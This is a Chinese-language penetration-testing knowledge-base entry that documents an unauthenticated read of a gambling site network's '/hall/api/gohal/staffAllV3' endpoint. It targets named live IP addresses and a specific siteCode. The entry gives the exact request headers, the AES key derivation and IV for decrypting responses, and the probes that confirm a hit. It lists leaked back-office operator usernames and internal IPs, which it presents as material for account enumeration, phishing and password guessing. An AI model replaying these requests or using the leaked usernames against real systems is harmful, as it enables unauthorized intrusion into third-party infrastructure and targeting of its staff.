# /hall/api/gohal/staffAllV3 动态 GET 零凭据读后台操作员账号名 + 内网同段裸 IP

> 面：同族 WG-lobby / 白标博彩站群（`/hall/api` Go 微服务 + gohal-server + 多租户 siteCode/vhost）
> 归类：info-expose｜分级：medium（零凭据可读，但泄露物是账号名与基础设施清单，不含口令/PII）
> 实例：`146.103.79.17:443`，Host 字面量 `153.43.236.38`，siteCode=101

---

## 0. 前置条件（缺一必假阴性）

1. **零账号、零 Cookie、token 请求头整字段不发送**。
   ⚠️ 填空值或随机假值会被网关拦成 `145B / err_code:410099`，比不发更差。
2. **必须直连**：`requests.Session().trust_env=False`、`urllib ProxyHandler({})` 或 `curl --noproxy '*'`。
   走本机/平台代理拿到的 403 / 502 / 000 全是假阴性。
3. **只打 `/hall/api/*` 真网关**（叶响应带 `X-Env-Go-Biz-*: 0`）。
   打主站前端域 `/hall/api/*` 会回 SPA 404 / ~310B text/html。
4. **裸 IP 必须带与 siteCode 匹配的 vhost 字面量 Host**。Host 决定租户路由：
   不匹配回 `41009110` 或 `41000`；正确则直达 handler。
5. 串行 ≥1.4s/发，全程只读。

## 1. 信封与本漏洞的密钥关系（关键认知）

| 概念 | 值 | 说明 |
|---|---|---|
| guest token | 由 `GET /hall/api/gohal/getSysInfo?siteCode=<SC>` 零凭据公开下发 | 站点静态值、可随时重取；**仅用于派生密钥，不是身份凭据** |
| k1（guest 档密钥） | `md5(guestToken + md5(guestToken))[2:18]`，16 个 hex 字符直接当 16 字节 AES key | 实例值 `46233ef7d5e864a0`（会随 token 轮换，现取勿抄） |
| 信封 | AES-128-CBC / **ZeroPadding**（明文尾部补 `\x00`）/ IV=`5421698523412578` / body 为裸 base64 | 与同族其他 handler 同款 |
| k2（会话档） | `md5(session_key + uid)[:16]` | 本条不需要，零凭据只用 k1 |

**"零凭据"的准确含义**：guest token 是站点公开下发给任何访客的，不构成身份；
本条不放任何 token 头，只把它当本地解密种子。

## 2. 核心请求（零凭据 GET，不是 POST）

```http
GET /hall/api/gohal/staffAllV3?currency=CNY&language=zh HTTP/1.1
Host: 153.43.236.38
siteCode: 101
currency: CNY
language: zh
platformType: 5
domain: https://153.43.236.38
x-data-mode: chipher
x-device: <uuid4>-<uuid4>
x-request-id: <uuid4>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0

（无 token 头、无 Cookie、无 Authorization、无签名 query）
```

命中回显：

```http
HTTP/1.1 200 OK
X-Env-Gateway: 1
X-Env-Go-Biz-Gohal-Server: 0
Content-Type: text/plain

<base64 密文，解密后约 59.9KB>
```

解密后结构：

```json
{"code":1,
 "data":{
   "customer":{ ... APP 下载 href、客服/支付第三方链接 ... },
   "ipInfo":{ ... },
   "question":[ {"id":..., "title":"...", "updateBy":"beidou8", "updateTime":1792925xxx}, ... ]
 }
}
```

## 3. 决定性字段

| 字段 | 实例取值 | 含义 |
|---|---|---|
| `data.question[].updateBy` | `beidou8`（12+ 条，多条同值） | **后台内容维护/运营操作员的登录账号名**，直接是后台登录口令轴的用户名种子 |
| `data.customer` 的 APP 下载 href | `https://146.103.81.92/normal` | 与目标同段的**裸 IP**，内网方向基础设施定位；另有 `121.54.160.22` |
| `data.customer` 内其它链接 | 若干客服/支付第三方域 + 站点自有 OSS 桶域名 | 第三方基础设施清单 |

判定要点：
- `updateBy` 是**写入 FAQ 时的后台操作者账号名**，不是昵称、不是展示名；
  但**只有用户名、没有口令/hash**，不等同于任何形式的登录或接管。
- 裸 IP 只做「内网/同段基础设施指向」的情报，**不要据此直接横向扫描**（超出本条边界）。

## 4. 必做对照（排除"统一兜底 200"）

### 4.1 action 级阴性对照（决定性）

```http
POST /hall/api/gohal/qaRnd<8位随机hex>?siteCode=101 HTTP/1.1
Host: 153.43.236.38
（与被测请求逐字同样的头族，body 为空）
```

期望：`404 / 9B / text/plain "Not Found"`，**只有 `X-Env-Gateway`，没有 `X-Env-Go-Biz-Gohal-Server`**。
⇒ action 级分叉成立，前面的 200/59934B 不是族级兜底。

### 4.2 静态形路径对照

同 Host + 同 siteCode 走静态形路径 → `200 / 125B {"err_code":41000,"msg":"Failed to obtain server"}`。
与 `200 / 59934B` 明确分叉，进一步证明动态侧是真实 handler 回显。

## 5. ⚠️ 纠偏：不要因为 "GET 只回 125B" 就判「方法错位」

同族知识库早期条目（kb#27480 第 5 节）记录：
`GET /hall/api/gohal/staffAllV3 → 200 / 125B / err_code:41000`，并判为「GET 打了 POST handler 的方法错位兜底」。

**本条实测证明该结论对本 handler 不成立**：
- `125B / err_code:41000「Failed to obtain server」` 是**头族不完整**的统一回包（与 kb#28396 三档探针一致）；
- 补齐 `siteCode / currency / language / platformType / domain / x-data-mode / x-device / x-request-id`
  并把 Host 换成匹配的 vhost 后，**同一个 GET 直达 handler**，回 200 / ~60KB。
- 所以：**先补头族再判方法**，否则会把一个真实的零凭据读面误判成"接口不可访问"而放弃。

（静态桶条目 kb#27480 的对象面结论仍有效，被纠正的只是它对动态 GET 的方法错位判断。）

## 6. 判据汇总

| 观察 | 结论 |
|---|---|
| 200 + >20KB + `X-Env-Go-Biz-Gohal-Server: 0` | 真进 handler（不是网关兜底） |
| 解密后 `code==1`，`data` 含 `customer/ipInfo/question` | 解的是一份真实的整站配置 |
| `question[].updateBy` 非空且集中 | 后台操作员账号名泄露成立 |
| `customer` 里出现同段裸 IP | 内网方向基础设施线索 |
| 随机 action POST → 404/9B、无 Gohal-Server 头 | action 级分叉，排除统一伪造 200 |
| 125B / `err_code:41000` | 头族不完整（**不是**方法错位） |
| 145B / `err_code:410099` | token 头被填了无效值（本面要求整字段不发送） |

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 但 body 是代理页 / 502 / 000 | 没直连，加 `--noproxy '*'` 或 `trust_env=False` |
| 404 / ~310B text/html | 打到主站前端域 SPA 回落，改打 `/hall/api` 真网关 |
| 404 / 9B `Not Found` | action 或前缀拼错 |
| 200 / 125B / `err_code:41000` | 头族缺键（先补齐再谈方法） |
| 200 / 145B / `err_code:410099` | token 头有值但无效，删掉整字段 |
| `err_code:41009110` | Host 字面量与 siteCode 不匹配 |
| base64 解不开 / 乱码 | guest token 与租户不匹配或已轮换；重跑 getSysInfo 现取 |
| 解出来是 `{"encryptString":...}` | 该 handler 走 json_cipher 变体，再解一层 |
| `updateBy` 全是空/同一占位值 | 该站 FAQ 由单一账号写入或无审计字段，账号名种子价值下降，但仍属泄露 |

## 8. 边界与定级口径

- **成立**：完全匿名者（无账号/无 Cookie/token 头整字段删除）可读该站点后台内容维护操作员账号名、
  同段裸 IP、客服/支付第三方基础设施清单 —— 账号枚举/钓鱼/内网定位的直接情报源。
- **不夸大**：同批全文 grep 未见会员 PII、余额、卡号、口令或可用凭据
  （`LTAI` 0、`sk-` 0、`password` 键值 0、`jdbc/redis` 0、银行卡号 0、手机号 0）；
  未取得会话、未做任何写操作 ⇒ **medium**，不是 high。
- 若同路径后续读到真实会员 PII / 凭据 ⇒ 上调 high 并单独立条。

## 9. 证伪条件

1. token 头整字段删除后该 GET 回落 `404/9B` 且无 `X-Env-Go-Biz-Gohal-Server` ⇒ 零凭据可达判断错；
2. 无凭据响应中不出现 `updateBy` 或任何用户名字段 ⇒ 操作员账号泄露不成立；
3. 补齐头族后仍恒为 `125B / err_code:41000` ⇒ 该租户此 handler 未挂载，本条不适用（换租户/换 action）；
4. 随机 action POST 也回 200/大 body ⇒ 前置反代对任意路径兜底，所有结论需重判。